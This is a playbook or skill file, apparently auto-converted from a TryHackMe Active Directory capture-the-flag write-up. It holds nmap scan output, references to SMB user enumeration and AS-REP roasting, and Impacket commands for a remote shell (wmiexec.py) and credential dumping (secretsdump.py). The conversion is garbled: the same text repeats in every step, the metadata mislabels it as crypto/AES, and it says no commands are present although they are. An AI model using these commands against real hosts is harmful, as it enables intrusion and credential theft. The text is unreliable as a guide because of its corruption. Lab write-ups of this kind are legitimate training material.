---
id: challenge-tryhackme-writeup-27327e
name: Tryhackme (writeup)
description: User.txt System.txt IP= {target_ip} 1- Nmap root@ubuntu:~# nmap -sC -sV -Pn -n -A {target_ip} Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times will be slower. Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-16 19:04 UTC Nmap scan report for {target_ip} Host is up (0.12s latency). Not shown: 989 filtered ports PORT STATE SERVICE VERSION 53/tcp open domain Simple DNS Plus 88/tcp open kerberos-sec Microsoft Windows Kerberos (server time: 2021-05-16 18:05:54Z) 135/tcp open msrpc Microsoft Windows RPC 139/tcp open netbios-ssn Microsoft Windows netbios-ssn 389/tcp o
category: crypto
triggers: [tryhackme writeup, aes, unknown, tryhackme, writeup]
tools: [nmap, file, john, smbclient, evil-winrm]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: psechopath-tryhackme-writeup-fe321a52791e
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# Tryhackme (writeup)

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `psechopath-tryhackme-writeup-fe321a52791e.json` (`TECH-D86B852519BC46B1`)
**Source validation:** `imported`

## When to use

- Tryhackme (writeup)
- aes
- Unknown

## Steps

### 1. Tasks

User.txt System.txt IP= {target_ip} 1- Nmap root@ubuntu:~# nmap -sC -sV -Pn -n -A {target_ip} Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times will be slower. Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-16 19:04 UTC Nmap scan report for {target_ip} Host is up (0.12s latency). Not shown: 989 filtered ports PORT STATE SERVICE VERSION 53/tcp open domain Simple DNS Plus 88/tcp open kerberos-sec Microsoft Windows Kerberos (server time: 2021-05-16 18:05:54Z) Documented artifact: We got this: Domain: vulnnet-rst.local Netbios name: WIN-2BO8M1OE1M1 >## 2-Enumerate SMB

**Expected:** root@ubuntu:~# wmiexec.py vulnnet-rst.local/a-whitehat@{target_ip} Impacket v0.9.23.dev1+20210315.121412.a16198c3 - Copyright 2020 SecureAuth Corporation Password: [*] SMBv3.0 dialect used [!] Launching semi-interactive shell - Careful what you execute [!] Press help for extra shell commands C:\> ... root@ubuntu:~# secretsdump.py vulnnet-rst.local/a-whitehat:******************@{target_ip} Impacket v0.9.23.dev1+20210315.121412.a16198c3 - Copyright 2020 SecureAuth Corporation [*] Service RemoteReg

### 2. Tasks (command 2)

User.txt System.txt IP= {target_ip} 1- Nmap root@ubuntu:~# nmap -sC -sV -Pn -n -A {target_ip} Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times will be slower. Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-16 19:04 UTC Nmap scan report for {target_ip} Host is up (0.12s latency). Not shown: 989 filtered ports PORT STATE SERVICE VERSION 53/tcp open domain Simple DNS Plus 88/tcp open kerberos-sec Microsoft Windows Kerberos (server time: 2021-05-16 18:05:54Z) Documented artifact: >## Username enumerate we will use lookupsid.py

**Expected:** root@ubuntu:~# wmiexec.py vulnnet-rst.local/a-whitehat@{target_ip} Impacket v0.9.23.dev1+20210315.121412.a16198c3 - Copyright 2020 SecureAuth Corporation Password: [*] SMBv3.0 dialect used [!] Launching semi-interactive shell - Careful what you execute [!] Press help for extra shell commands C:\> ... root@ubuntu:~# secretsdump.py vulnnet-rst.local/a-whitehat:******************@{target_ip} Impacket v0.9.23.dev1+20210315.121412.a16198c3 - Copyright 2020 SecureAuth Corporation [*] Service RemoteReg

### 3. Tasks (command 3)

User.txt System.txt IP= {target_ip} 1- Nmap root@ubuntu:~# nmap -sC -sV -Pn -n -A {target_ip} Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times will be slower. Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-16 19:04 UTC Nmap scan report for {target_ip} Host is up (0.12s latency). Not shown: 989 filtered ports PORT STATE SERVICE VERSION 53/tcp open domain Simple DNS Plus 88/tcp open kerberos-sec Microsoft Windows Kerberos (server time: 2021-05-16 18:05:54Z) Documented artifact: we found some users, let's create file with this users >## GetNPUsers

**Expected:** root@ubuntu:~# wmiexec.py vulnnet-rst.local/a-whitehat@{target_ip} Impacket v0.9.23.dev1+20210315.121412.a16198c3 - Copyright 2020 SecureAuth Corporation Password: [*] SMBv3.0 dialect used [!] Launching semi-interactive shell - Careful what you execute [!] Press help for extra shell commands C:\> ... root@ubuntu:~# secretsdump.py vulnnet-rst.local/a-whitehat:******************@{target_ip} Impacket v0.9.23.dev1+20210315.121412.a16198c3 - Copyright 2020 SecureAuth Corporation [*] Service RemoteReg

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
